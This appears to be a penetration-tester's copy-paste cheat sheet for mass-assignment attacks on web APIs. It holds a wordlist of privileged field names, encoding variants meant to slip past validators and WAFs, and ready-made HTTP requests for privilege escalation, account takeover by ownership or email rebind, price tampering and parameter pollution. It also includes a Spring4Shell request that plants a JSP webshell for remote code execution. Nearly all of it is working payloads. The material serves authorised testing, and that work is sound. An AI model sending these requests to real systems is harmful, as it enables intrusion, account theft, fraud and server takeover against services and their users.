# Payloads & Cheat Sheet

Copy-paste library. Replace `‹…›` and target your own test objects. Confirm every
write with a read-back (`02` §1, `05`).

---

## Sensitive field-name wordlist (spray-and-diff)

Match the API's existing convention (snake / camel / flat). Full discovery flow in
`02` §6.

```
# ── privilege / role ──────────────────────────────────────────────
isAdmin  is_admin  admin  IsAdmin  superuser  is_superuser  is_staff
role  roles  role_id  roleId  user_role  roleName  authorities  grantedRole
group  groups  group_id  usergroup  membership
permissions  perms  privilege  privileges  scope  scopes  acl  capabilities
accountType  account_type  type  tier  plan  level  access_level  grade

# ── trust / state flags ───────────────────────────────────────────
verified  is_verified  isVerified  email_verified  email_confirmed  confirmed
phone_verified  kyc_verified  identity_verified
active  is_active  enabled  disabled  banned  is_banned  locked  suspended
approved  is_approved  reviewed  moderated  whitelisted
status  state  stage  published  is_published  visibility  public  private
featured  is_featured  pinned  verified_badge  trusted

# ── ownership / identity ──────────────────────────────────────────
id  uuid  user_id  userId  owner_id  ownerId  author_id  created_by  creator_id
account_id  accountId  org_id  orgId  organization_id  tenant_id  team_id
customer_id  parent_id  group_id  assignee_id

# ── credentials / auth ────────────────────────────────────────────
password  password_hash  passwordHash  reset_password_token  reset_sent_at
otp_required_for_login  two_factor_enabled  2fa_enabled  mfa  provider  provider_uid

# ── money / limits ────────────────────────────────────────────────
balance  credit  credits  wallet  points  loyalty_points  amount  price  cost
discount  discount_percent  coupon  total  subtotal  currency  is_paid  paid
payment_status  is_free  quota  limit  rate_limit  storage_limit  api_quota

# ── lifecycle / audit ─────────────────────────────────────────────
created_at  updated_at  createdAt  updatedAt  deleted  is_deleted  deleted_at
version  __v  revision  locked_at
```

---

## Wire-shape matrix (the SAME field, every encoding)

Pick `role=admin` as the example; apply the shape to any field above.

### JSON body
```json
{"role":"admin"}                              // flat
{"user":{"role":"admin"}}                     // nested object (Rails/Laravel/Spring bean/Mongoose subdoc)
{"roles":["admin"]}                           // array/collection
{"role":["admin"]}                            // array-wrap to dodge scalar validators
{"user":{"roles_attributes":[{"name":"admin"}]}}   // Rails nested attributes
{"settings":{"role":"admin"}}                 // privileged value inside a fillable JSON column
{"role":"admin","isAdmin":true,"is_staff":true,"permissions":["*"]}   // shotgun
```

### Form-encoded body
```
role=admin                                    # flat
user[role]=admin                              # nested (Rails/Laravel/ASP.NET/PHP style)
user.role=admin                               # dotted (Spring DataBinder / Struts OGNL)
role[]=admin                                  # array
roles[0]=admin                                # indexed array
user[roles_attributes][0][name]=admin         # Rails nested attributes
account.owner.id=1                            # deep dotted property (Spring)
```

### XML body (serializer fork — `04` F8)
```xml
<user><name>Bob</name><role>admin</role><verified>true</verified></user>
```

### Boolean / truthy coercion (binder vs validator mismatch)
```
verified=true    verified=1    verified="true"    verified="on"    verified="1"    verified[]=
```

### Key mangling (WAF/allow-list evasion — `03` §H)
```json
{"Role":"admin"}  {" role":"admin"}  {"role":"admin"}  {"is_admin":1}  {"role":{"toString":"admin"}}
```

---

## Ready-made request templates

### Privilege escalation at signup
```http
POST /api/register HTTP/1.1
Content-Type: application/json

{"email":"me@test.invalid","password":"Passw0rd!","role":"admin","is_staff":true,"verified":true}
```

### Profile-update privesc (+ read-back)
```http
PATCH /api/users/me HTTP/1.1
Content-Type: application/json

{"name":"Bob","isAdmin":true}
```
```http
GET /api/users/me HTTP/1.1          # confirm "isAdmin":true came back
```

### Object/account takeover by ownership rebind
```http
PUT /api/documents/‹id› HTTP/1.1
Content-Type: application/json

{"owner_id":‹your-id›}
```

### Email-rebind ATO (skip verification)
```http
PATCH /api/account HTTP/1.1
Content-Type: application/json

{"email":"attacker@evil.invalid","email_confirmed":true}
```

### Price / financial tamper
```http
POST /api/cart/items HTTP/1.1
Content-Type: application/json

{"product_id":42,"quantity":1,"price":0.01,"discount_percent":100}
```

### Query+body param smuggle (merged params)
```http
POST /api/users/me?role=admin HTTP/1.1
Content-Type: application/json

{"name":"Bob"}
```

### HTTP Parameter Pollution (validator/binder split)
```http
POST /api/users/me HTTP/1.1
Content-Type: application/x-www-form-urlencoded

name=Bob&role=user&role=admin
```

### Spring4Shell (RCE — `04` §Spring, `../el-ognl-injection`)
```http
POST /path HTTP/1.1
Content-Type: application/x-www-form-urlencoded

class.module.classLoader.resources.context.parent.pipeline.first.pattern=‹jsp-webshell›&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=
```

---

## Framework shape quick-pick

| Framework | Preferred shape |
|-----------|-----------------|
| Rails | `user[field]=` or `{"user":{...}}`; nested attrs `*_attributes` |
| Spring | flat `field=`, dotted `a.b.c=`, `class.module.classLoader.*` (RCE) |
| Django/DRF | flat JSON `{"is_superuser":true}` |
| Laravel | nested `user[field]=` or flat JSON; target fillable JSON columns |
| ASP.NET | flat form `Field=value` / JSON onto entity |
| Mongoose/Sequelize/TypeORM | flat JSON matching schema/entity property names |
| Grails/Struts | `obj.field=` dotted (OGNL) |

> Spray benign unknown key first (`03` A2) to confirm the binder is permissive, then
> substitute the sensitive field. Read back to confirm.
